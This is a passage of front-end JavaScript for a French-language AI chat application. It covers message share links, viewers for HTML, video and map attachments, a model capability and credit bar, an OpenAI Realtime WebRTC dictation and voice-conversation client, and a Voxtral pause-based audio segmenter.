        <button type="button" data-share-action="regenerate">Régénérer le lien</button>
        <button type="button" data-share-action="revoke" class="danger">Révoquer le lien</button>`;
    document.body.appendChild(pop);

    // Pixels d'écran → pixels de page (taille d'affichage, cf. head-meta.php).
    const z = window.miaUiZoom ? window.miaUiZoom() : 1;
    const rect = btn.getBoundingClientRect();
    pop.style.left = `${Math.max(8, Math.min(rect.left, window.innerWidth - pop.offsetWidth * z - 8)) / z}px`;
    pop.style.top  = `${(rect.bottom + 6) / z}px`;

    pop.addEventListener('click', async (ev) => {
        const action = ev.target.closest('[data-share-action]')?.dataset.shareAction;
        if (!action) return;
        closeSharePopover();
        try {
            if (action === 'copy') {
                await copyShareLink(token);
            } else if (action === 'regenerate') {
                const data = await shareCreationRequest(msgId, true);
                if (data && data.token) {
                    setShareButtonsState(msgId, data.token);
                    await copyShareLink(data.token);
                    showToast(t('Nouveau lien généré — l\'ancien est désactivé.'), 'success');
                }
            } else if (action === 'revoke') {
                await unshareCreationRequest(msgId);
                setShareButtonsState(msgId, '');
                showToast(t('Lien révoqué : il n\'est plus accessible.'), 'info');
            }
        } catch (_err) {
            showToast(t('Action de partage impossible. Réessayez.'), 'error');
        }
    });

    // Fermeture au clic hors du menu (différée : le clic courant ne doit pas fermer).
    setTimeout(() => {
        document.addEventListener('click', function onDocClick(ev) {
            if (!ev.target.closest('#sharePopover')) {
                closeSharePopover();
                document.removeEventListener('click', onDocClick);
            }
        });
    }, 0);
}

async function handleShareCreationClick(btn) {
    const msgId = btn.dataset.msgId;
    if (!msgId) return;

    if (btn.dataset.shareToken) {
        openSharePopover(btn);
        return;
    }

    try {
        const data = await shareCreationRequest(msgId, false);
        if (data && data.token) {
            setShareButtonsState(msgId, data.token);
            await copyShareLink(data.token);
        } else {
            showToast(data?.error || t('Partage impossible.'), 'error');
        }
    } catch (_err) {
        showToast(t('Partage impossible. Réessayez.'), 'error');
    }
}

async function handleRichCardClick(e) {
    const shareCreationBtn = e.target.closest('.btn-share-creation');
    if (shareCreationBtn) {
        await handleShareCreationClick(shareCreationBtn);
        return;
    }
    const openBtn     = e.target.closest('.btn-open-html-viewer');
    const downloadBtn = e.target.closest('.btn-download-html');
    const externalBtn = e.target.closest('.btn-open-html-external');
    const openVideoBtn = e.target.closest('.btn-open-video-viewer');
    const downloadVideoBtn = e.target.closest('.btn-download-video');
    const openMapBtn  = e.target.closest('.btn-open-map-viewer');
    if (!openBtn && !downloadBtn && !externalBtn && !openVideoBtn && !downloadVideoBtn && !openMapBtn) return;

    // ----- Carte / itinéraire -----
    if (openMapBtn) {
        const msgId = openMapBtn.dataset.msgId;
        if (msgId && currentMapMsgId == msgId && currentMapSpec) {
            openMapViewer(currentMapSpec, msgId, false);
            return;
        }
        openMapViewer(null, null, true);
        setMapLoadingText(t('Chargement de l\'itinéraire…'));
        try {
            const res  = await fetch(`/chat/message/${msgId}/map`, { headers: { 'X-CSRF-Token': csrfToken } });
            const data = await res.json();
            if (data && data.map) {
                openMapViewer(data.map, msgId || null, false);
            } else {
                closeMapViewer();
            }
        } catch (err) {
            closeMapViewer();
        }
        return;
    }

    // ----- HTML -----
    if (openBtn || downloadBtn || externalBtn) {
        const trigger = openBtn || downloadBtn || externalBtn;
        const msgId = trigger.dataset.msgId;
        let html = (msgId && currentHtmlMsgId == msgId) ? currentHtmlContent : null;

        if (!html && msgId) {
            if (openBtn) openHtmlViewer(null, null, true);
            try {
                const res  = await fetch(`/chat/message/${msgId}/html`, { headers: { 'X-CSRF-Token': csrfToken } });
                const data = await res.json();
                html = data.html || '';
                if (html) {
                    currentHtmlContent = html;
                    currentHtmlMsgId   = msgId;
                }
            } catch (err) {
                if (openBtn) closeHtmlViewer();
                return;
            }
        }

        if (openBtn && html) openHtmlViewer(html, msgId || null, false);
        if (downloadBtn && html) {
            downloadHtml(html, (downloadBtn.dataset.filename || 'page.html'));
        }
        if (externalBtn && html) {
            openHtmlInExternalWindow(html);
        }
        return;
    }

    // ----- Vidéo -----
    if (openVideoBtn || downloadVideoBtn) {
        const trigger = openVideoBtn || downloadVideoBtn;
        const msgId = trigger.dataset.msgId;
        let videoUrl = trigger.dataset.videoUrl || '';
        let videoFilename = trigger.dataset.filename || 'video.mp4';

        if (!videoUrl && msgId && currentVideoMsgId == msgId) {
            videoUrl = currentVideoUrl;
        }

        if (!videoUrl && msgId) {
            if (openVideoBtn) openVideoViewer(null, null, true, null);
            try {
                const res  = await fetch(`/chat/message/${msgId}/video`, { headers: { 'X-CSRF-Token': csrfToken } });
                const data = await res.json();
                videoUrl = data.video_url || '';
                videoFilename = data.filename || videoFilename;
            } catch (err) {
                if (openVideoBtn) closeVideoViewer();
                return;
            }
        }

        if (!videoUrl) {
            if (openVideoBtn) closeVideoViewer();
            return;
        }

        if (openVideoBtn) {
            openVideoViewer(videoUrl, msgId || null, false, null, videoFilename);
        }
        if (downloadVideoBtn) {
            downloadVideoFromUrl(videoUrl, videoFilename || 'video.mp4');
        }
    }
}

function bindRichCardsDelegation() {
    if (richCardsDelegationBound) return;
    richCardsDelegationBound = true;
    const chatMessagesEl = document.getElementById('chatMessages');
    chatMessagesEl?.addEventListener('click', handleRichCardClick);
}

function initRichAttachmentsUi() {
    bindViewerControls();
    bindRichCardsDelegation();
}

if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', initRichAttachmentsUi, { once: true });
} else {
    initRichAttachmentsUi();
}

// ---- Barre de capacités LLM ----
function buildCapsHtml(llmKey) {
    const info = window.LLM_INFO?.[llmKey];
    if (!info) return '';

    const tags     = info.tags || [];
    const canWeb   = info.web_native || tags.includes('web');
    const canImg   = tags.includes('vision');
    const canFile  = tags.includes('fichiers');
    const canTools = !!info.tool_use;

    const cap = (ok, label, hint) =>
        `<span class="llm-cap ${ok ? 'llm-cap-ok' : 'llm-cap-no'}" title="${hint}">${ok ? '✓' : '✗'} ${label}</span>`;

    // Coût en clair : ≈ crédits d'une réponse (et d'une recherche Internet),
    // estimés par le serveur avec les tarifs de la facturation (CreditEstimate).
    const credits = Number(info.credits || 0);
    // Recherche annoncée seulement là où le bandeau dit « Internet » : ailleurs
    // la ligne se contredirait.
    const search  = canWeb ? Number(info.search_credits || 0) : 0;
    const cost = credits > 0
        ? `<span class="llm-cap llm-cap-cost" title="${escAttr(t('Estimé avec les tarifs appliqués à vos crédits, sur les réponses récentes de ce modèle. Une conversation longue, des fichiers ou des connecteurs coûtent davantage.'))}">${escHtml(t('≈ {n} crédits par réponse', { n: formatInt(credits) }))}${search > 0 ? ' · ' + escHtml(t('≈ {n} par recherche Internet', { n: formatInt(search) })) : ''}</span>`
        : '';

    return cap(canWeb,  'Internet', t('Permet au modele de faire des recherches web en ligne.'))
         + cap(canImg,  'Images', t('Permet au modele de lire et analyser des images.'))
         + cap(canFile, 'Fichiers', t('Permet au modele de traiter des fichiers joints.'))
         + cap(canTools, t('Connecteurs'), t('Permet au modele de piloter les connecteurs du menu + (Google Drive, Gmail, Agenda).'))
         + cost;
}

function updateLlmInfoBar(llmKey) {
    const html = buildCapsHtml(llmKey);
    const bar  = document.getElementById('llmInfoBar');
    const caps = document.getElementById('llmCapsBar');
    if (bar)  bar.innerHTML  = html;
    if (caps) caps.innerHTML = html;
    // Les connecteurs du menu « + » suivent la capacité du modèle courant
    window.syncConnectorCompat?.();
    // « Version soignée » des cartes de présentation et de classeur aussi.
    window.MiaFiles?.refreshNative?.();
}

// Garantit l'initialisation de l'info LLM même sans picker interactif.
updateLlmInfoBar(llmSelect?.value);
updateTopToolbarMeta();
applyQuotaStatus(window.CREDIT_QUOTA_STATUS || null);
applyConversationCreditsTotal(window.CONVERSATION_CREDITS_TOTAL || 0);

// ---- Fermeture modale quota ----
document.getElementById('quotaModalClose')?.addEventListener('click', () => {
    document.getElementById('quotaModal').style.display = 'none';
});

/* =========================================================
   Socle Realtime — OpenAI Realtime GA (WebRTC + transcription)
   Partagé par la DICTÉE (texte dans le champ) et la CONVERSATION
   vocale (tours envoyés, réponse lue) : une seule plomberie —
   jeton éphémère, micro, WebRTC, reconnexion, facturation.
   ========================================================= */
// Micro capté avec annulation d'écho, réduction de bruit et gain
// automatique DEMANDÉS — la plupart des navigateurs les activent d'office,
// pas tous, et la conversation vocale en dépend : micro ouvert pendant que
// MIA lit (interruption à la voix), sa propre voix ne doit pas y repasser.
const MIC_CONSTRAINTS = { echoCancellation: true, noiseSuppression: true, autoGainControl: true };

function createRealtimeTranscriber(opts) {
    // dictation | conversation | interruption — ce dernier : la seconde session
    // de la conversation vocale, où le micro ne part que pendant que MIA lit.
    const purpose = ['conversation', 'interruption'].includes(opts.purpose) ? opts.purpose : 'dictation';
    // Capture GARDÉE entre deux écoutes (conversation, hors iPhone et iPad) :
    // relâcher le micro n'envoie plus rien, mais ne referme pas la capture —
    // la reprendre est alors immédiat, sans nouvel appel au système.
    const keepsCapture = () => !!(opts.keepCapture && opts.keepCapture());

    let pc = null;            // RTCPeerConnection
    let dc = null;            // RTCDataChannel "oai-events"
    let mediaStream = null;
    let sender = null;        // RTCRtpSender de la piste micro (détachable)
    let micTrack = null;
    let recording = false;    // session voulue par l'utilisateur
    let connecting = false;   // clic → session réellement active
    let wantMic = true;       // piste envoyée à OpenAI ; false = silence (rien d'écouté, rien de facturé)
    let micAttached = false;
    let micGen = 0;           // numéro de prise du micro : une acquisition périmée est relâchée
    let activeModel = '';
    // Détections de fin de tour proposées par le serveur avec le jeton
    // (conversation) : `base` = celle de la session, `fast` = courte, pour
    // entendre un « stop » pendant que MIA lit. Cf. setTurnDetection.
    let turnDetections = {};
    let tdCurrent = 'base';
    let tdSeq = 0;
    let tdRejected = false;   // OpenAI a refusé un changement : on n'insiste plus
    let tdPendingAt = 0;      // ms ; changement envoyé, pas encore confirmé (`session.updated`)
    const TD_CONFIRM_MS = 5000;

    function emitState() { opts.onState?.({ connecting, recording }); }
    function setLoading(on) { connecting = on; emitState(); }
    function fail(message, payload = null) {
        if (opts.onFatal) opts.onFatal(message, payload);
        // Cause présentée par le serveur (crédit épuisé, accès refusé…) :
        // même toast que le reste de l'application, jamais une alerte brute.
        else showLlmErrorToast(payload, message, t('Dictée impossible'));
    }

    // Chien de garde du silence. La panne qu'on corrige ici était INVISIBLE :
    // session ouverte, micro au rouge, aucune erreur, aucun texte. Tant qu'un
    // premier signal (parole détectée, transcription) n'est pas arrivé, on le
    // dit — seulement micro attaché : en conversation, MIA parle pendant que
    // le micro est détaché, et aucun texte n'est attendu.
    const SILENCE_MS = 9000;
    let silenceTimer = null;
    let gotSignal = false;

    function noteSignal() {
        gotSignal = true;
        clearTimeout(silenceTimer);
        silenceTimer = null;
    }

    function armSilenceWatchdog() {
        clearTimeout(silenceTimer);
        silenceTimer = setTimeout(() => {
            if (!recording || !micAttached || gotSignal) return;
            // Micro ouvert SANS attendre de parole (la conversation le garde
            // ouvert pendant que MIA lit, pour entendre un « stop ») : le
            // silence de l'utilisateur y est la règle, pas une panne.
            if (opts.expectsSpeech && !opts.expectsSpeech()) return;
            console.warn('[mic] aucun évènement de transcription après', SILENCE_MS, 'ms — modèle', activeModel);
            showToast(opts.silenceMessage || t('Dictée : aucun texte reçu. Vérifiez que le micro capte du son.'), 'error');
        }, SILENCE_MS);
    }

    // Facturation : l'audio part en WebRTC direct vers OpenAI, le serveur ne
    // voit jamais une seconde d'audio. C'est donc le navigateur qui rapporte
    // les secondes ÉCOUTÉES de chaque session à sa fermeture (arrêt, envoi du
    // message, reconnexion, fermeture de l'onglet) — en `sendBeacon`, qui
    // survit au déchargement de la page. Seules les périodes micro attaché
    // comptent : en conversation, le temps où MIA parle n'envoie rien à
    // OpenAI. Best-effort : un rapport perdu ne bloque rien, il manque juste
    // au grand livre.
    let listenStartedAt = 0;  // ms ; 0 = micro détaché
    let listenedMs = 0;       // segments clos de la session courante

    function openListenSegment() { if (!listenStartedAt) listenStartedAt = Date.now(); }
    function closeListenSegment() {
        if (listenStartedAt) {
            listenedMs += Date.now() - listenStartedAt;
            listenStartedAt = 0;
        }
    }
    function reportDictationUsage() {
        closeListenSegment();
        const seconds = Math.max(0, listenedMs / 1000);
        listenedMs = 0;
        if (seconds < 1) return;
        const fd = new FormData();
        fd.append('csrf_token', csrfToken);
        fd.append('seconds', seconds.toFixed(1));
        fd.append('model', activeModel);
        fd.append('conversation_id', convId() || '');
        try {
            if (navigator.sendBeacon) {
                navigator.sendBeacon('/chat/realtime-transcription/usage', fd);
            } else {
                fetch('/chat/realtime-transcription/usage', { method: 'POST', body: fd, keepalive: true }).catch(() => {});
            }
        } catch (_) {}
    }
    window.addEventListener('pagehide', () => { if (recording) reportDictationUsage(); });

    // Micro attaché / relâché. Relâcher = `replaceTrack(null)` (plus un paquet
    // RTP : rien n'est transcrit ni facturé) ET arrêt de la capture. L'arrêt
    // n'est pas un détail : tant qu'une capture est ouverte, iOS garde la
    // session audio en mode « appel » — la voix de MIA sort par l'écouteur, à
    // volume réduit, et les boutons de volume n'y changent rien. Capture
    // fermée, la lecture repasse par le haut-parleur, au volume du média. La
    // session OpenAI reste ouverte (aucune reconnexion), le micro est repris
    // à l'écoute suivante — la permission a déjà été accordée sur la page.
    //
    // Hors iPhone et iPad (opts.keepCapture), la capture est GARDÉE : la
    // piste est seulement coupée et retirée de l'émetteur. Rien ne part chez
    // OpenAI, rien n'est transcrit ni facturé, mais reprendre le micro ne
    // redemande rien au système — c'était un à deux dixièmes de seconde à
    // chaque bascule, deux fois par tour, et les premiers mots dits juste
    // après la voix de MIA étaient perdus.
    async function attachMic() {
        wantMic = true;
        if (!recording) return;
        const gen = ++micGen;
        // Piste gardée mais devenue MUETTE : la conversation vocale tient deux
        // sessions, donc deux captures du même micro, et certains navigateurs
        // n'en servent qu'une à la fois — celle qui a été prise en dernier.
        // Une piste muette enverrait du silence (« aucun son reçu ») : on la
        // referme, la capture est reprise ci-dessous.
        if (micTrack && micTrack.readyState === 'live' && micTrack.muted) {
            try { mediaStream?.getTracks().forEach(piste => piste.stop()); } catch (_) {}
            try { micTrack.stop(); } catch (_) {}
            mediaStream = micTrack = null;
        }
        if (!micTrack || micTrack.readyState !== 'live') {
            let stream;
            try {
                stream = await navigator.mediaDevices.getUserMedia({ audio: MIC_CONSTRAINTS });
            } catch (_) {
                if (gen !== micGen || !wantMic || !recording) return;
                fail(t('Accès au micro refusé.'));
                stopRecording();
                return;
            }
            if (gen !== micGen || !wantMic || !recording) {
                try { stream.getTracks().forEach(piste => piste.stop()); } catch (_) {}
                return;
            }
            mediaStream = stream;
            micTrack = stream.getAudioTracks()[0];
        }
        if (sender && micTrack) {
            micTrack.enabled = true; // coupée par releaseMic quand la capture est gardée
            try { await sender.replaceTrack(micTrack); } catch (_) {}
            if (gen !== micGen || !wantMic || !recording) return;
        }
        micAttached = true;
        openListenSegment();
        gotSignal = false;
        armSilenceWatchdog();
    }
    function releaseMic() {
        wantMic = false;
        micGen++;
        micAttached = false;
        closeListenSegment();
        clearTimeout(silenceTimer);
        silenceTimer = null;
        if (sender) sender.replaceTrack(null).catch(() => {});
        if (keepsCapture() && micTrack && micTrack.readyState === 'live') {
            micTrack.enabled = false; // capture gardée : muette, prête à reprendre
            return;
        }
        try { mediaStream?.getTracks().forEach(piste => piste.stop()); } catch (_) {}
        try { micTrack?.stop(); } catch (_) {}
        mediaStream = micTrack = null;
    }

    // Détection de fin de tour changée EN COURS de session (`session.update`,
    // documenté pour les sessions de transcription). Pendant que MIA lit, la
    // détection de la session — faite pour écouter une demande — laisse un
    // « stop » sec plusieurs secondes en suspens. La conversation pose donc
    // une détection plus vive le temps de la lecture, et revient à celle de
    // la session pour écouter. Les deux réglages viennent du serveur, et sont
    // du MÊME type : OpenAI ignore un changement de type en cours de session
    // (cf. ChatController::interruptionTurnDetection).
    // Refusé par OpenAI : on ne réessaie plus de la page, la session garde sa
    // détection d'origine — jamais une conversation coupée pour un réglage de
    // confort. Le refus se reconnaît à NOTRE identifiant (`error.event_id`),
    // ou, s'il n'est pas rendu, à ce qu'il arrive pendant qu'un changement
    // attend sa confirmation : ce socle n'envoie rien d'autre à la session.
    function setTurnDetection(name) {
        const td = turnDetections[name];
        if (!td || tdRejected || name === tdCurrent) return false;
        if (!dc || dc.readyState !== 'open') return false;
        try {
            dc.send(JSON.stringify({
                type: 'session.update',
                event_id: 'mia_td_' + (++tdSeq),
                session: { type: 'transcription', audio: { input: { turn_detection: td } } },
            }));
        } catch (_) { return false; }
        tdCurrent = name;
        tdPendingAt = Date.now();
        return true;
    }
    function turnDetectionPending() {
        return tdPendingAt > 0 && Date.now() - tdPendingAt < TD_CONFIRM_MS;
    }

    function teardown() {
        reportDictationUsage();
        clearTimeout(silenceTimer);
        silenceTimer = null;
        try { dc?.close(); } catch (_) {}
        try { pc?.getSenders().forEach(s => { try { s.track?.stop(); } catch (_) {} }); } catch (_) {}
        try { pc?.close(); } catch (_) {}
        try { mediaStream?.getTracks().forEach(piste => piste.stop()); } catch (_) {}
        try { micTrack?.stop(); } catch (_) {}
        dc = pc = mediaStream = sender = micTrack = null;
        micAttached = false;
    }

    // Reconnexion automatique si la session se ferme (timeout d'inactivité,
    // erreur réseau…) tant que l'utilisateur n'a pas explicitement arrêté.
    function reconnectLater(why) {
        console.warn('[mic]', why, '— reconnect');
        reportDictationUsage();
        try { pc?.close(); } catch (_) {}
        try { mediaStream?.getTracks().forEach(piste => piste.stop()); } catch (_) {}
        try { micTrack?.stop(); } catch (_) {}
        dc = pc = mediaStream = sender = micTrack = null;
        micAttached = false;
        setTimeout(() => { if (recording) startRecording(); }, 300);
    }

    // Erreurs qu'OpenAI émet sans que la session soit compromise : les
    // remonter en alerte couperait la dictée pour rien.
    const BENIGN_ERRORS = new Set([
        'input_audio_buffer_commit_empty',
        'response_cancel_not_active',
    ]);

    // Chaque évènement porte l'identifiant de SON tour de parole (`item_id`) :
    // la conversation s'en sert pour savoir QUAND une phrase a commencé —
    // pendant que MIA lisait, ou à l'écoute. La dictée l'ignore.
    function handleEvent(m) {
        const type = m.type || '';
        const itemId = m.item_id || '';
        if (type === 'input_audio_buffer.speech_started') {
            // Détection de tour serveur (conversation) : la parole est vue,
            // même si le texte n'arrive qu'à la fin du tour.
            noteSignal();
            opts.onSpeechStart?.(itemId);
        } else if (type === 'session.updated' || type === 'transcription_session.updated') {
            tdPendingAt = 0; // changement de détection confirmé
        } else if (type === 'input_audio_buffer.speech_stopped') {
            opts.onSpeechStop?.(itemId);
        } else if (type.endsWith('input_audio_transcription.delta') || type === 'transcript.delta') {
            noteSignal();
            opts.onDelta?.(m.delta || m.transcript || '', itemId);
        } else if (type.endsWith('input_audio_transcription.completed') || type === 'transcript.completed') {
            noteSignal();
            opts.onCompleted?.(m.transcript || m.delta || '', itemId);
        } else if (type === 'error') {
            const e = m.error || {};
            // Changement de détection de tour refusé : la session continue
            // avec sa détection d'origine, et l'on n'insiste plus.
            if (String(e.event_id || '').startsWith('mia_td_') || turnDetectionPending()) {
                console.warn('[mic] turn detection update refused', e.code || e.type || '', e.message || '');
                tdRejected = true;
                tdCurrent = 'base';
                tdPendingAt = 0;
                return;
            }
            console.error('[mic] OpenAI error', JSON.stringify(m, null, 2));
            if (BENIGN_ERRORS.has(e.code)) return;
            const payload = openAiSessionError(e.code || e.type, 0);
            fail(payload ? payload.message : t('OpenAI a interrompu la transcription. Réessayez dans un instant.'), payload);
            stopRecording();
        }
    }

    /** Ouvre (ou rouvre) la session. Rend true si elle est établie. */
    async function startRecording() {
        // Spinner immédiat au 1er démarrage (pas sur les reconnexions auto où
        // recording est déjà vrai) : signale que le micro se connecte.
        const isInitial = !recording;
        if (isInitial) setLoading(true);

        let token, model;
        try {
            const body = new FormData();
            body.append('purpose', purpose);
            const r = await fetchWithSessionGuard('/chat/realtime-transcription', {
                method: 'POST',
                headers: { 'X-CSRF-Token': csrfToken },
                body,
            });
            if (!r.ok) {
                const err = await r.json().catch(() => ({}));
                // Quota atteint : même fenêtre que pour un message, et le micro
                // s'arrête — y compris quand ce refus survient sur une
                // reconnexion automatique, en pleine dictée. Une session
                // d'arrière-plan (opts.background) n'ouvre aucune fenêtre : la
                // session principale la montrera, c'est le même quota.
                if (!opts.background && handleQuotaExceededPayload(err)) {
                    stopRecording();
                    setLoading(false);
                    return false;
                }
                console.warn('[mic] session error', err);
                // Le serveur présente la cause (crédit épuisé chez OpenAI,
                // accès refusé…) : jamais le message brut du fournisseur.
                const refusal = new Error(err.error || t('Session refusée'));
                refusal.payload = err.llm_error || null;
                throw refusal;
            }
            const data = await r.json();
            token = data?.client_secret;
            model = data?.model || 'gpt-live-transcribe';
            activeModel = model;
            // Nouvelle session : elle démarre sur SA détection de tour.
            turnDetections = (data && data.turn_detections) || {};
            tdCurrent = 'base';
            tdPendingAt = 0;
            if (!token) throw new Error(t('Token éphémère manquant'));
        } catch (e) {
            setLoading(false);
            fail(e.message || t('Impossible de démarrer la dictée.'), e.payload || null);
            // Refus sur une reconnexion automatique (dictée coupée par
            // l'administrateur, session refusée…) : le micro ne reste pas au
            // rouge sur une session qui n'existe plus.
            if (recording) stopRecording();
            return false;
        }

        // Micro pris AVANT la connexion quand il est voulu (dictée, début
        // d'écoute) ; sur une reconnexion pendant que MIA parle (wantMic
        // faux), rien n'est capturé — attachMic le reprendra.
        if (wantMic) {
            try {
                mediaStream = await navigator.mediaDevices.getUserMedia({ audio: MIC_CONSTRAINTS });
                micTrack = mediaStream.getAudioTracks()[0];
            } catch (_) {
                setLoading(false);
                fail(t('Accès au micro refusé.'));
                if (recording) stopRecording();
                return false;
            }
        }

        try {
            pc = new RTCPeerConnection();
            pc.addEventListener('connectionstatechange', () => {
                if (!pc) return;
                const st = pc.connectionState;
                if (recording && (st === 'failed' || st === 'disconnected' || st === 'closed')) {
                    reconnectLater('pc state ' + st);
                }
            });
            // Data channel pour recevoir les events de transcription
            dc = pc.createDataChannel('oai-events');
            dc.addEventListener('message', (ev) => {
                try { handleEvent(JSON.parse(ev.data)); } catch (_) {}
            });
            dc.addEventListener('close', () => {
                if (recording) reconnectLater('data channel closed during recording');
            });
            // Émetteur audio, avec ou sans piste : un transceiver `sendrecv`
            // vide accepte une piste plus tard par replaceTrack, sans
            // renégociation (cf. attachMic / releaseMic).
            const tx = pc.addTransceiver(micTrack || 'audio', {
                direction: 'sendrecv',
                streams: mediaStream ? [mediaStream] : [],
            });
            sender = tx.sender;
            // OpenAI peut aussi envoyer un transceiver audio retour — on l'ignore
            pc.addTransceiver('audio', { direction: 'recvonly' });

            const offer = await pc.createOffer();
            await pc.setLocalDescription(offer);

            // GA WebRTC : POST SDP sur /v1/realtime/calls (et non /v1/realtime).
            // Le modèle vient déjà du token éphémère (session pré-configurée).
            const sdpRes = await fetch('https://api.openai.com/v1/realtime/calls', {
                method: 'POST',
                body: offer.sdp,
                headers: {
                    'Authorization': 'Bearer ' + token,
                    'Content-Type': 'application/sdp',
                },
            });
            if (!sdpRes.ok) {
                const txt = await sdpRes.text().catch(() => '');
                console.warn('[mic] SDP exchange ' + sdpRes.status + ' — ' + txt.slice(0, 200));
                let code = '';
                try { const j = JSON.parse(txt); code = (j && j.error && (j.error.code || j.error.type)) || ''; } catch (_e) { /* corps non JSON */ }
                const payload = openAiSessionError(code, sdpRes.status);
                const refusal = new Error(payload ? payload.message : t('Échec connexion WebRTC.'));
                refusal.payload = payload;
                throw refusal;
            }
            const answerSdp = await sdpRes.text();
            await pc.setRemoteDescription({ type: 'answer', sdp: answerSdp });
        } catch (e) {
            console.error('[mic] WebRTC setup failed', e);
            fail(e.message || t('Échec connexion WebRTC.'), e.payload || null);
            setLoading(false);
            recording = false;
            emitState();
            teardown();
            opts.onStopped?.();
            return false;
        }

        if (isInitial) {
            recording = true;
            setLoading(false);
            opts.onStarted?.();
        }
        // La session OpenAI facture à partir d'ici — si le micro est voulu.
        if (wantMic) attachMic();
        else releaseMic();
        return true;
    }

    function stopRecording() {
        setLoading(false);
        if (!recording) return;
        recording = false;
        emitState();
        teardown();
        opts.onStopped?.();
    }

    return {
        start: startRecording,
        stop: stopRecording,
        attachMic,
        releaseMic,
        setTurnDetection,
        isRecording: () => recording,
        isConnecting: () => connecting,
        model: () => activeModel,
    };
}

/* =========================================================
   Socle Voxtral (Mistral) — dictée phrase par phrase
   Même interface que createRealtimeTranscriber pour la dictée
   (start, stop, isRecording, isConnecting ; onState, onStarted,
   onCompleted). Voxtral transcrit des FICHIERS : le micro est
   écouté ici, découpé aux pauses (une phrase = un court WAV
   16 kHz mono) et chaque phrase part au serveur, qui la relaie
   à Mistral avec la clé de l'instance et facture la durée que
   Mistral a mesurée. Les phrases partent en parallèle, leur
   texte est posé dans l'ordre où elles ont été dites.
   ========================================================= */
const VoxtralCut = {
    TARGET_RATE: 16000,
    PAUSE_MS: 700,          // silence qui clôt une phrase
    MIN_SPEECH_MS: 250,     // en dessous : un bruit, rien à transcrire
    MAX_SEGMENT_MS: 25000,  // phrase coupée d'office (≈ 800 Ko de WAV)
    PREROLL_MS: 300,        // le début du premier mot, entendu avant le seuil
    /** Seuil de parole : au-dessus du bruit de fond, jamais sous un plancher. */
    threshold(noise) { return Math.max(0.012, noise * 3.5); },
    /** Rééchantillonne vers 16 kHz par moyenne de fenêtre (pure). */
    downsample(input, inRate) {
        if (inRate === this.TARGET_RATE) return Float32Array.from(input);
        const ratio = inRate / this.TARGET_RATE;
        const out = new Float32Array(Math.floor(input.length / ratio));
        for (let i = 0; i < out.length; i++) {
            const a = Math.floor(i * ratio);
            const b = Math.min(input.length, Math.floor((i + 1) * ratio));
            let sum = 0;
            for (let j = a; j < b; j++) sum += input[j];
            out[i] = b > a ? sum / (b - a) : 0;
        }
        return out;
    },
    rms(input) {
        let sum = 0;
        for (let i = 0; i < input.length; i++) sum += input[i] * input[i];
        return input.length ? Math.sqrt(sum / input.length) : 0;
    },
    /** WAV PCM 16 bits mono à partir d'échantillons flottants (pure). */
    wav(samples, rate) {
        const buf = new ArrayBuffer(44 + samples.length * 2);
        const v = new DataView(buf);
        const str = (o, s) => { for (let i = 0; i < s.length; i++) v.setUint8(o + i, s.charCodeAt(i)); };
        str(0, 'RIFF'); v.setUint32(4, 36 + samples.length * 2, true); str(8, 'WAVE');
        str(12, 'fmt '); v.setUint32(16, 16, true); v.setUint16(20, 1, true); v.setUint16(22, 1, true);
        v.setUint32(24, rate, true); v.setUint32(28, rate * 2, true); v.setUint16(32, 2, true); v.setUint16(34, 16, true);
        str(36, 'data'); v.setUint32(40, samples.length * 2, true);
        for (let i = 0; i < samples.length; i++) {
            const s = Math.max(-1, Math.min(1, samples[i]));
            v.setInt16(44 + i * 2, s < 0 ? s * 0x8000 : s * 0x7fff, true);
        }
        return buf;
    },
    /**
     * Découpeur aux pauses (pur, sans DOM) : on lui donne chaque tampon du
     * micro, il rend les phrases terminées (tableaux d'échantillons 16 kHz).
     */
    cutter() {
        const self = this;
        let noise = 0.004, inSpeech = false, chunks = [], segMs = 0, speechMs = 0, silenceMs = 0;
        let preroll = [], prerollMs = 0;
        const done = [];
        function close() {
            if (speechMs >= self.MIN_SPEECH_MS) done.push(concat(chunks));
            inSpeech = false; chunks = []; segMs = 0; speechMs = 0; silenceMs = 0;
            preroll = []; prerollMs = 0;
        }
        function concat(list) {
            let n = 0; list.forEach(c => { n += c.length; });
            const out = new Float32Array(n); let o = 0;
            list.forEach(c => { out.set(c, o); o += c.length; });
            return out;
        }
        return {
            /** @returns {boolean} vrai si le tampon portait de la parole */
            push(input, inRate) {
                const ms = input.length / inRate * 1000;
                const level = self.rms(input);
                const voiced = level > self.threshold(noise);
                if (!voiced) noise = Math.max(0.002, noise * 0.9 + level * 0.1);
                const pcm = self.downsample(input, inRate);
                if (!inSpeech) {
                    if (!voiced) {
                        preroll.push({ pcm, ms }); prerollMs += ms;
                        while (preroll.length > 1 && prerollMs - preroll[0].ms >= self.PREROLL_MS) prerollMs -= preroll.shift().ms;
                        return false;
                    }
                    inSpeech = true;
                    chunks = preroll.map(p => p.pcm); segMs = prerollMs;
                    preroll = []; prerollMs = 0;
                }
                chunks.push(pcm); segMs += ms;
                if (voiced) { speechMs += ms; silenceMs = 0; } else { silenceMs += ms; }
                if (silenceMs >= self.PAUSE_MS || segMs >= self.MAX_SEGMENT_MS) close();
                return voiced;
            },
            /** Arrêt : la phrase en cours part si elle porte de la parole. */
            flush() { if (inSpeech) close(); },
            take() { return done.splice(0, done.length); },
        };
    },
};
if (typeof window !== 'undefined') window.MiaVoxtralCut = VoxtralCut;

function createVoxtralTranscriber(opts) {
    const SILENCE_MS = 9000;
    let recording = false, connecting = false;
    let stream = null, audioCtx = null, source = null, proc = null;
    let cutter = null;
    let gen = 0;               // numéro de session : une phrase d'une dictée abandonnée est ignorée
    let order = Promise.resolve();
    let pending = 0, failed = false, emitted = false, heard = false;
    let silenceTimer = null;

    function emitState() { opts.onState?.({ connecting, recording }); }
    function setPending(n) { pending = n; opts.onPending?.(pending); }
    function fail(message, payload = null) {
        showLlmErrorToast(payload, message, t('Dictée impossible'));
    }

    function send(samples) {
        const myGen = gen;
        const fd = new FormData();
        fd.append('audio', new Blob([VoxtralCut.wav(samples, VoxtralCut.TARGET_RATE)], { type: 'audio/wav' }), 'dictee.wav');
        fd.append('conversation_id', convId() || '');
        setPending(pending + 1);
        // Envoi tout de suite (en parallèle) ; le texte, lui, est posé dans
        // l'ordre où les phrases ont été dites.
        const request = fetchWithSessionGuard('/chat/dictation/transcribe', {
            method: 'POST',
            headers: { 'X-CSRF-Token': csrfToken },
            body: fd,
        }).then(async r => ({ ok: r.ok, data: await r.json().catch(() => ({})) }))
          .catch(() => ({ ok: false, data: {} }));
        order = order.then(() => request).then(({ ok, data }) => {
            if (myGen !== gen) return;
